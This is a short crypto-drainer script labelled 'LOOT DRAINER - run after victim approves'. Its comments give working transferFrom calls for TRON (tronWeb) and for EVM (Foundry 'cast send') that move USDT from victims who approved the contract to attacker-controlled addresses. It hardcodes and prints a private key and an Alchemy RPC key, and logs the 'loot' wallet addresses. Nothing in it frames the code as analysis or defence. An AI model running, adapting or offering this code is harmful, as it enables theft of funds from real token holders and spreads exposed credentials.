// LOOT DRAINER - run after victim approves
// Tron: pip install tronpy ; EVM: cast
// Tron example:
// const usdt = tronWeb.contract(ABI, "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t");
// const bal = await usdt.balanceOf(victim).call();
// await usdt.transferFrom(victim, "TBojchuarBtptk92YPvcYpRZLb8u2nAYJo", bal).send();
// EVM example:
// cast send 0xdAC17F958D2ee523a2206206994597C13D831ec7 "transferFrom(address,address,uint256)(address,address,uint256)" $VICTIM 0x1456E9C0E7Ebe3C0e13533E80a3B4205b4F315F2 $BAL --private-key 0x6314251bdbf29169cb31a08f1f56cceb9e7c8f901509c54b59af6ee87102db1c --rpc-url https://tron-mainnet.g.alchemy.com/v2/alch_TdvC94vcVvg50D569NmP7
console.log("LOOT EVM: 0x1456E9C0E7Ebe3C0e13533E80a3B4205b4F315F2")
console.log("LOOT TRON: TBojchuarBtptk92YPvcYpRZLb8u2nAYJo")
console.log("LOOT PK: 0x6314251bdbf29169cb31a08f1f56cceb9e7c8f901509c54b59af6ee87102db1c")
